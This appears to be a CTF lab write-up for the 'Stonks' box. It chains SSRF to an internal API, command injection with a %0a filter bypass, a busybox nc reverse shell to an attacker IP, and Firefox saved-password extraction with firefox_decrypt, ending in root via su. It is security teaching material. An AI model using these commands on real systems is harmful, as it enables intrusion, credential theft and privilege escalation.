# Stonks - SSRF, Command Injection and Linux Privilege Escalation

## Objective

Exploit vulnerabilities in a web application to gain initial access to the server, identify internal services, exploit a Server-Side Request Forgery (SSRF) vulnerability, achieve command execution, and perform privilege escalation until obtaining `root` access.

**Scenario:** CTF Lab - HackingClub  
**System:** Linux  
**Application:** Stonks  
**Main Vectors:** SSRF, Command Injection, and credentials stored in the Firefox profile.

---

## 1. Initial Application Reconnaissance

When accessing the IP address provided by the lab, we found a web application with an authentication page.

The interface presents the following fields:

- Email.
- Password.
- Remember me.
- Login.
- Password recovery.

During the initial analysis, we identified the need to discover other available routes in the application.

### 1.1. Directory and Endpoint Enumeration

We performed fuzzing using `ffuf` to identify accessible directories and files.

```bash
ffuf -u http://<IP_DA_VPN>/FUZZ \
-w /usr/share/wordlists/dirb/common.txt \
-mc 200
```

**Result:** We identified the endpoint:

```text
/register
```

This route allows a user to register in the application.

---

## 2. Registration and Authenticated Application Analysis

After completing the registration, we were redirected to the application's dashboard.

In the authenticated area, we found the `Stocks` functionality, which displays charts related to the United States stock market.

The application also provides a feature for adding stocks to the portfolio.

During testing, we added a ticker that was already present in the portfolio, using a quantity greater than zero.

The application displayed a message stating that changes could take up to two days to be reflected in the portfolio.

### 2.1. Request Interception

Using Burp Suite, we intercepted the request responsible for adding a stock to the portfolio.

During the analysis, we identified that the application sends a request to the Yahoo Finance API.

The request body contains a parameter named `url`, which specifies the address the application will access.

Observed structural example:

```json
{
  "url": "http://<URL_EXTERNA>"
}
```

**Important point:** The URL parameter is controlled by the user and processed by the server.

This characteristic makes it possible to investigate the potential for SSRF (Server-Side Request Forgery).

---

## 3. SSRF Identification and Exploitation

Analysis of the request revealed that we could control the address accessed by the server.

This allows us to test whether the application can send requests to internal services that are not directly accessible from the attacker's machine.

### 3.1. Testing Access to Internal Services

We used Burp Suite Intruder to test different local ports.

The strategy consists of inserting the `§` marker into the URL port and using a list of known ports as the payload.

Structural example:

```text
http://localhost:§PORT§
```

The objective is to identify services listening on the server's internal interfaces.

### 3.2. Identification of the Service on Port 8080

During testing, we identified an HTTP `200` response on port `8080`, containing the message:

```text
Cannot GET /
```

This response indicates that an application is responding on port 8080, although the root route does not provide a GET resource.

**Result:** Identification of an internal service accessible through the SSRF vulnerability.

### 3.3. Enumeration of Internal Endpoints

After identifying the service, we performed fuzzing to discover available endpoints in the internal application.

Since the original endpoint uses POST requests, we configured `ffuf` to use this method.

```bash
ffuf \
-w /usr/share/wordlists/seclists/Fuzzing/fuzz-Bo0m.txt \
-X POST \
-d '{"url":"http://localhost:8080/FUZZ"}' \
-H "Cookie: stonks_session=<SESSION>" \
-H "Content-Type: application/json" \
-u http://<IP_DA_VPN>/addStock \
-fs 8
```

**Note:** The session cookie must be replaced with a valid value obtained during authentication in the lab.

### 3.4. Identification of API Documentation

During fuzzing, we identified two interesting responses:

```text
api-docs
swagger.json
```

Both returned HTTP status `200`.

By accessing the `swagger.json` resource through the vulnerable functionality, we were able to retrieve the internal API documentation.

**Result:** Discovery of documentation that allowed us to identify additional endpoints and functionalities of the internal service.

---

## 4. Identification of the Command Execution Endpoint

While analyzing the `swagger.json` file, we found an interesting endpoint:

```text
/api/v1-beta/connect
```

The documentation describes its functionality as a direct connection to the central stock market.

We also identified a required parameter:

| Parameter | Type | Required | Description |
|---|---|---|---|
| `host` | String | Yes | Host used to establish the connection |

The documentation includes a description related to executing a ping command to check the availability of the specified host.

Example host provided:

```text
http://stonks.hc
```

**Important point:** Using a user-controlled parameter in an operation that executes commands on the operating system represents a potential Command Injection attack surface.

---

## 5. Command Injection Exploitation

Analysis of the endpoint revealed that the application performs a ping operation using the value received in the `host` parameter.

Based on this, we investigated the possibility of injecting additional commands into the parameter's processing.

### 5.1. Identification of the Character Filter

During testing, we attempted to use the `;` character to separate commands.

However, the application returned:

```text
Access denied
```

This indicates the existence of a filtering mechanism that blocks certain characters.

### 5.2. Filter Bypass

In the scenario presented by the lab, we identified that replacing the `;` character with a newline encoded as `%0a` allowed us to bypass the observed filter.

```text
%0a
```

**Result:** We were able to validate the possibility of command injection through the endpoint.

> Note: The PDF presents the bypass technique but does not fully document all the values in the original request. Therefore, no additional parameters or payloads have been assumed.

---

## 6. Obtaining a Reverse Shell

After validating command execution, the next step presented in the lab consists of establishing a reverse connection to the attack machine.

For this purpose, we used a listener on the attacking machine.

After confirming that the connection was received, we replaced the test command with the reverse shell payload presented in the lab.

**Command presented:**

```bash
busybox nc <IP_VPN> 80 -e /bin/bash
```

### 6.1. Shell Upgrade

After establishing the connection, we upgraded the shell to obtain an interactive terminal.

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**Result:** We gained access to the server using the following user:

```text
investor
```

---

## 7. First Flag Capture

After gaining access as the `investor` user, we began enumerating the home directory.

```bash
ls -la
```

During the analysis, we identified several hidden files and directories.

Among them, we found:

```text
.mozilla/
```

The presence of this directory indicates that the Mozilla Firefox browser is used by the user.

We also identified the file:

```text
user.txt
```

Reading the file:

```bash
cat user.txt
```

**Result:** First flag identified.

---

## 8. Identification of Credentials Stored in Firefox

During the enumeration of the `investor` user's home directory, we identified the directory:

```text
.mozilla/
```

This directory deserves attention because Firefox can store authentication information and credentials associated with the user's profile.

Based on this discovery, we investigated the possibility of recovering credentials stored locally.

### 8.1. Obtaining the Firefox Decrypt Tool

On the attacking machine, we cloned the repository for the `firefox_decrypt` tool.

```bash
git clone https://github.com/unode/firefox_decrypt.git
```

The tool allows us to work with authentication data stored in Firefox profiles.

### 8.2. Transferring the Tool to the Server

To transfer the file to the target machine, we started an HTTP server using Python.

On the attacking machine:

```bash
python3 -m http.server 80
```

On the target machine:

```bash
wget http://<IP_DA_VPN>/firefox_decrypt.py
```

### 8.3. First Execution of the Tool

Initially, we executed:

```bash
python3 firefox_decrypt.py
```

However, the tool returned an error related to the location of the Firefox profile.

The message indicated that the default path did not correspond to a valid profile.

**Result:** It was necessary to manually identify the correct profile directory.

---

## 9. Locating the Firefox Profile

Accessing the Firefox profiles directory, we found a folder with a random name and the `default-esr` suffix.

```bash
ls -la .mozilla/firefox/
```

The directory identified in the lab had the following structure:

```text
.mozilla/
└── firefox/
    └── <PROFILE_ID>.default-esr/
```

This directory contains the files associated with the profile used by the browser.

### 9.1. Credential Extraction

After identifying the correct profile, we executed the tool by passing the path as an argument.

```bash
python3 firefox_decrypt.py .mozilla/firefox/<PROFILE_ID>.default-esr
```

The tool successfully located the information stored in the profile and displayed the recovered credentials.

**Result:** Identification of a password stored in the Firefox profile.

> Note: The password appears partially or completely hidden in the original PDF evidence. Its value has not been assumed or reconstructed.

---

## 10. Privilege Escalation to root

Using the recovered credential, we attempted to switch to another user using the `su` command.

```bash
su
```

After entering the recovered password, we were able to obtain a shell with administrative privileges.

We validated the current user:

```bash
whoami
```

Expected result:

```text
root
```

**Result:** Privilege escalation completed.

---

## 11. Root Flag Capture

After obtaining administrative access, we accessed the `/root` directory.

```bash
cd /root
```

We listed the available files:

```bash
ls -la
```

We identified the file:

```text
root.txt
```

Reading the file:

```bash
cat root.txt
```

**Result:** Root flag identified.

---

## 12. Conclusion

The environment was compromised through a chain of vulnerabilities and discoveries made during enumeration.

The observed sequence was:

1. **Reconnaissance:** Identification of the web application and authentication page.
2. **Fuzzing:** Discovery of the `/register` route.
3. **Request Analysis:** Identification of a user-controlled `url` parameter.
4. **SSRF:** Access to internal services through the application.
5. **Internal Enumeration:** Identification of the service on port `8080`.
6. **Documentation Discovery:** Location of `api-docs` and `swagger.json`.
7. **Command Injection:** Identification of an endpoint that executes ping using a user-controlled parameter.
8. **Bypass:** Circumvention of the character filter using `%0a`.
9. **Initial Access:** Obtaining a shell as `investor`.
10. **Credential Discovery:** Identification of a Firefox profile containing stored credentials.
11. **Privilege Escalation:** Password recovery and use of `su` to obtain `root` access.

---

## 13. Vulnerabilities and Points of Attention

| Vulnerability | Impact |
|---|---|
| SSRF | Access to internal services not exposed externally |
| Swagger documentation exposure | Disclosure of internal endpoints and functionalities |
| Command Injection | Possibility of command execution on the server |
| Insufficient character filtering | Possibility of bypassing validation mechanisms |
| Credentials stored in the Firefox profile | Exposure of authentication information |
| Credential reuse | Possibility of moving to privileged accounts |

---

## 14. Lessons Learned

- Directory enumeration can reveal registration functionality and other attack surfaces.
- Requests intercepted through Burp Suite can reveal user-controlled parameters.
- Parameters that accept URLs should be investigated for potential SSRF vulnerabilities.
- Internal services may expose applications and APIs that are not directly accessible from the external network.
- Swagger documentation can reveal important endpoints and parameters for security analysis.
- Functionality that executes operating system commands should be assessed for potential Command Injection vulnerabilities.
- Filters based only on specific characters may be insufficient to prevent injection attacks.
- Browser profiles can store sensitive information.
- Home directory enumeration should include hidden files and directories.
- Analysis of stored credentials can reveal opportunities for lateral movement and privilege escalation.

---

**Category:** Web Exploitation / Linux Privilege Escalation  
**Techniques:** Reconnaissance, Fuzzing, SSRF, Internal Service Discovery, Swagger Enumeration, Command Injection, Filter Bypass, Reverse Shell, Credential Discovery, Firefox Decrypt, Privilege Escalation.

**Result:** `root` access obtained in the CTF lab.
